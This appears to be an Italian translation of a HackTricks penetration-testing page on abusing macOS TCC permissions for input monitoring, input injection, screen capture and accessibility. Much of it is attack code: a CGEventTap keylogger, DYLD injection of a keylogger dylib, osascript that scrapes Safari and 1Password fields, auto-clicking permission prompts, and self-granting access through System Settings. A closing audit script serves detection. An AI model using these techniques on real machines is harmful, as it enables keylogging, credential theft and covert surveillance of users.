# <span class="translation-source-anchor" id="macos-input-monitoring-screen-capture--accessibility-abuse"></span>Abuso del monitoraggio dell’input, dell’acquisizione dello schermo e dell’accessibilità in macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Panoramica

Tre servizi TCC correlati controllano il modo in cui le applicazioni possono osservare e interagire con la sessione desktop dell’utente:

| Servizio TCC | Autorizzazione | Funzionalità |
|---|---|---|
| `kTCCServiceListenEvent` | **Monitoraggio dell’input** | Leggere tutti gli eventi di tastiera e mouse a livello di sistema (keylogging) |
| `kTCCServicePostEvent` | **Iniezione dell’input** | Iniettare eventi sintetici di tastiera e mouse |
| `kTCCServiceScreenCapture` | **Acquisizione dello schermo** | Leggere il buffer del display, acquisire schermate e registrare lo schermo |
| `kTCCServiceAccessibility` | **Accessibilità** | Controllare altre applicazioni tramite l’API AXUIElement e leggere gli elementi dell’interfaccia utente |

Queste autorizzazioni costituiscono **la combinazione più pericolosa** su macOS: insieme consentono di:
- Registrare ogni tasto premuto (password, messaggi, carte di credito)
- Registrare lo schermo e tutti i contenuti visibili
- Iniettare input sintetici (fare clic sui pulsanti, approvare finestre di dialogo)
- Ottenere il controllo completo dell’interfaccia grafica, equivalente all’accesso fisico

---

## <span class="translation-source-anchor" id="input-monitoring-ktccservicelistenevent"></span>Monitoraggio dell’input (kTCCServiceListenEvent)

### <span class="translation-source-anchor" id="how-it-works"></span>Come funziona

macOS utilizza l’API **`CGEventTap`** per consentire ai processi di intercettare gli eventi di input del sistema di eventi Quartz. Un processo con l’autorizzazione ListenEvent può creare un tap di eventi che riceve **ogni evento di tastiera e mouse** prima o dopo che raggiunga l’applicazione di destinazione.<sup>[[1]](#references)</sup>

```objc
// Create an event tap that captures all key-down events
CGEventMask mask = CGEventMaskBit(kCGEventKeyDown) | CGEventMaskBit(kCGEventFlagsChanged);

CFMachPortRef tap = CGEventTapCreate(
    kCGSessionEventTap,        // Tap at the session level (all apps)
    kCGHeadInsertEventTap,     // Insert before the event reaches the app
    kCGEventTapOptionListenOnly, // Listen only (don't modify events)
    mask,
    eventCallback,             // Callback receives every matching event
    NULL
);

// The callback receives every keyDown in the entire session:
CGEventRef eventCallback(CGEventTapProxy proxy, CGEventType type,
                         CGEventRef event, void *userInfo) {
    UniChar chars[4];
    UniCharCount len;
    CGEventKeyboardGetUnicodeString(event, 4, &len, chars);
    // chars now contains what the user typed
    return event;
}
```

### <span class="translation-source-anchor" id="finding-entitled-binaries"></span>Individuare i binari con entitlement

```bash
# Find processes with input monitoring TCC grants
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceListenEvent';"

# System-level grants
sudo sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceListenEvent';"
```

### <span class="translation-source-anchor" id="attack-keylogging-via-code-injection"></span>Attacco: keylogging tramite iniezione di codice

Se un binario con il permesso ListenEvent ha anche la **convalida delle librerie disabilitata** o **consente le variabili d'ambiente DYLD**, un aggressore può iniettare una dylib che registra un CGEventTap:

```bash
# Check if the target allows code injection
codesign -d --entitlements - /path/to/input-monitor-app 2>&1 | \
  grep -E "allow-dyld|disable-library-validation"

# If both are present, inject a keylogger dylib:
DYLD_INSERT_LIBRARIES=/tmp/keylogger.dylib /path/to/input-monitor-app
```

La dylib iniettata eredita l'autorizzazione TCC ListenEvent del processo bersaglio e acquisisce tutti i tasti premuti.

### <span class="translation-source-anchor" id="attack-credential-harvesting"></span>Attacco: furto di credenziali

Un keylogger sofisticato può correlare i tasti premuti con l'applicazione attiva:

```objc
// Get the frontmost application to contextualize keystrokes
NSRunningApplication *frontApp = [[NSWorkspace sharedWorkspace] frontmostApplication];
NSString *appName = frontApp.localizedName;

// If appName is "Safari" or "Chrome" and the URL bar contains a login page,
// the next typed sequence is likely a password
```

---

## <span class="translation-source-anchor" id="input-injection-ktccservicepostevent"></span>Iniezione di input (kTCCServicePostEvent)

### <span class="translation-source-anchor" id="how-it-works-1"></span>Come funziona

Il permesso PostEvent consente di creare un event tap con **`kCGEventTapOptionDefault`** (che può modificare/iniettare eventi) anziché ListenOnly.<sup>[[1]](#references)</sup> Ciò permette di:

```objc
// Inject a keystroke
CGEventRef keyDown = CGEventCreateKeyboardEvent(NULL, kVK_Return, true);
CGEventRef keyUp = CGEventCreateKeyboardEvent(NULL, kVK_Return, false);
CGEventPost(kCGSessionEventTap, keyDown);
CGEventPost(kCGSessionEventTap, keyUp);

// Inject a mouse click at coordinates
CGEventRef click = CGEventCreateMouseEvent(NULL, kCGEventLeftMouseDown,
                                           CGPointMake(100, 200),
                                           kCGMouseButtonLeft);
CGEventPost(kCGSessionEventTap, click);
```

### <span class="translation-source-anchor" id="attack-automated-tcc-prompt-approval"></span>Attacco: approvazione automatizzata delle richieste TCC

Con PostEvent, un aggressore può **simulare un clic su «Consenti»** nelle finestre di dialogo dei permessi TCC:

```bash
# Using cliclick (if available) or direct CGEvent injection:
# 1. Trigger a TCC prompt for the malware
# 2. Wait for the dialog to appear
# 3. Inject a mouse click on the "Allow" button coordinates
# 4. Malware now has the requested permission
```

---

## <span class="translation-source-anchor" id="screen-capture-ktccservicescreencapture"></span>Acquisizione dello schermo (kTCCServiceScreenCapture)

### <span class="translation-source-anchor" id="how-it-works-2"></span>Come funziona

Il permesso di acquisizione dello schermo consente di leggere il buffer del display usando:
- **`CGWindowListCreateImage`** — acquisisce qualsiasi finestra o l'intero schermo
- **`ScreenCaptureKit`** (macOS 12.3+) — API moderna per lo streaming dei contenuti dello schermo<sup>[[3]](#references)</sup>
- **`CGDisplayStream`** — acquisizione dello schermo accelerata tramite hardware

```objc
// Capture the entire main display
CGImageRef screenshot = CGWindowListCreateImage(
    CGRectInfinite,
    kCGWindowListOptionOnScreenOnly,
    kCGNullWindowID,
    kCGWindowImageDefault
);
// screenshot contains everything visible on screen
```

### <span class="translation-source-anchor" id="finding-screen-capture-clients"></span>Individuazione dei client di acquisizione dello schermo

```bash
# TCC database query
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceScreenCapture';"

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables WHERE tccPermsStr LIKE '%kTCCServiceScreenCapture%';"
```

### <span class="translation-source-anchor" id="attack-credential-capture-via-ocr"></span>Attacco: acquisizione di credenziali tramite OCR

Un processo iniettato per l'acquisizione dello schermo può acquisire periodicamente fotogrammi e usare l'OCR per estrarre le password:

```bash
# Basic screen capture from a process with the TCC grant
screencapture -x /tmp/screen.png

# Capture a specific window (by window ID)
screencapture -x -l <windowID> /tmp/window.png
```

> [!WARNING]
> A partire da **macOS Sonoma**, l'acquisizione dello schermo mostra un **indicatore persistente** nella barra dei menu. Nelle versioni precedenti, la registrazione dello schermo poteva essere completamente invisibile. Tuttavia, una breve acquisizione di un singolo fotogramma potrebbe comunque passare inosservata agli utenti.

### <span class="translation-source-anchor" id="attack-session-recording"></span>Attacco: registrazione della sessione

La registrazione continua dello schermo fornisce una riproduzione completa della sessione dell'utente:

```objc
// Using ScreenCaptureKit for streaming capture (macOS 12.3+)
// This captures frames continuously with minimal CPU impact
SCStreamConfiguration *config = [[SCStreamConfiguration alloc] init];
config.width = 1920;
config.height = 1080;
config.minimumFrameInterval = CMTimeMake(1, 5); // 5 FPS
// Stream captures everything: passwords, documents, private messages
```

---

## <span class="translation-source-anchor" id="accessibility-ktccserviceaccessibility"></span>Accessibilità (kTCCServiceAccessibility)

### <span class="translation-source-anchor" id="how-it-works-3"></span>Come funziona

L'accesso all'accessibilità consente di controllare altre applicazioni tramite l'**API AXUIElement**.<sup>[[2]](#references)</sup> Un processo con accesso all'accessibilità può:

1. **Leggere** qualsiasi elemento dell’interfaccia utente in qualsiasi applicazione (campi di testo, etichette, pulsanti, menu)
2. **Fare clic** sui pulsanti e interagire con i controlli
3. **Digitare** testo in qualsiasi campo di testo
4. **Navigare** nei menu e nelle finestre di dialogo
5. **Estrarre** i dati visualizzati da qualsiasi applicazione in esecuzione

```objc
// Get the frontmost application
AXUIElementRef app = AXUIElementCreateApplication(pid);

// Get its windows
CFArrayRef windows;
AXUIElementCopyAttributeValue(app, kAXWindowsAttribute, (CFTypeRef *)&windows);

// Read a text field's value
AXUIElementRef textField = /* find the text field */;
CFTypeRef value;
AXUIElementCopyAttributeValue(textField, kAXValueAttribute, &value);
// value contains whatever text is displayed in the field
```

### <span class="translation-source-anchor" id="attack-self-granting-tcc-permissions"></span>Attacco: concessione autonoma delle autorizzazioni TCC

L’abuso più pericoloso delle funzioni di accessibilità consiste nel **navigare nelle Impostazioni di Sistema per concedere al proprio malware ulteriori autorizzazioni**.<sup>[[4]](#references)</sup>

```bash
# Using osascript with accessibility access:
# Navigate to Privacy & Security > Full Disk Access
osascript -e '
tell application "System Settings"
    activate
    delay 1
end tell
tell application "System Events"
    tell process "System Settings"
        -- Navigate to Privacy & Security
        -- Click the lock to authenticate
        -- Toggle on Full Disk Access for the malware
    end tell
end tell'
```

### <span class="translation-source-anchor" id="attack-cross-application-data-scraping"></span>Attacco: estrazione di dati tra applicazioni

```bash
# Read data from any application's UI
osascript -e 'tell application "System Events" to get value of text field 1 of window 1 of process "Safari"'

# Get all visible window titles
osascript -e 'tell application "System Events" to get name of every window of every process whose visible is true'

# Scrape password manager display (if unlocked and visible)
osascript -e 'tell application "System Events" to get value of every text field of window 1 of process "1Password"'
```

### <span class="translation-source-anchor" id="attack-automated-user-actions"></span>Attacco: azioni automatizzate dell’utente

```bash
# Click a specific UI element
osascript -e '
tell application "System Events"
    tell process "Finder"
        click button "Allow" of window 1
    end tell
end tell'

# Type text into focused field
osascript -e 'tell application "System Events" to keystroke "malicious command"'
osascript -e 'tell application "System Events" to key code 36' -- Press Enter
```

---

## <span class="translation-source-anchor" id="attack-chains"></span>Catene di attacco

### <span class="translation-source-anchor" id="chain-input-monitoring--screen-capture--complete-surveillance"></span>Catena: monitoraggio dell’input + acquisizione dello schermo = sorveglianza completa

```
1. Inject into binary with ListenEvent + ScreenCapture
2. CGEventTap captures all keystrokes
3. Periodic screen captures provide visual context
4. Correlate: keystroke timing + active window + screen content
5. Result: passwords, private messages, financial data
```

### <span class="translation-source-anchor" id="chain-accessibility--postevent--full-remote-control"></span>Catena: accessibilità + PostEvent = controllo remoto completo

```
1. Inject into binary with Accessibility + PostEvent
2. Use AXUIElement to read current screen state
3. Use CGEventPost to inject keystrokes and clicks
4. Navigate System Settings to grant more permissions
5. Open Terminal, type commands as if the user did it
6. Result: equivalent to physical keyboard/mouse access
```

### <span class="translation-source-anchor" id="chain-accessibility--self-grant-cameramic--surveillance"></span>Catena: accessibilità → concessione autonoma dell’accesso alla fotocamera e al microfono → sorveglianza

```
1. Start with only Accessibility permission
2. Open System Settings > Privacy & Security > Camera
3. Use accessibility API to toggle camera access for malware
4. Repeat for Microphone, Screen Recording, Full Disk Access
5. Malware now has full surveillance capabilities
6. Result: one TCC permission escalates to total control
```

---

## <span class="translation-source-anchor" id="detection--enumeration"></span>Rilevamento ed enumerazione

```bash
#!/bin/bash
echo "=== TCC Input/Screen/Accessibility Audit ==="

for db in "$HOME/Library/Application Support/com.apple.TCC/TCC.db" "/Library/Application Support/com.apple.TCC/TCC.db"; do
  echo -e "\n[*] Database: $db"
  for svc in kTCCServiceListenEvent kTCCServicePostEvent kTCCServiceScreenCapture kTCCServiceAccessibility; do
    echo "  $svc:"
    sqlite3 "$db" "SELECT '    ' || client || ' (auth=' || auth_value || ')' FROM access WHERE service='$svc' AND auth_value=2;" 2>/dev/null
  done
done

echo -e "\n[*] Processes with injectable + input monitoring:"
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE tccPermsStr LIKE '%kTCCServiceListenEvent%'
  AND (noLibVal=1 OR allowDyldEnv=1);" 2>/dev/null
```

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Apple Developer — Intercettazioni degli eventi](https://developer.apple.com/documentation/coregraphics/quartz_event_services)
- [2] [Apple Developer — API di accessibilità](https://developer.apple.com/documentation/applicationservices/axuielement_h)
- [3] [Sviluppatore Apple — ScreenCaptureKit](https://developer.apple.com/documentation/screencapturekit)
- [4] [Objective-See — Eventi sintetici e sicurezza dell’interfaccia utente su macOS](https://objective-see.org/blog/blog_0x36.html)

{{#include ../../../banners/hacktricks-training.md}}
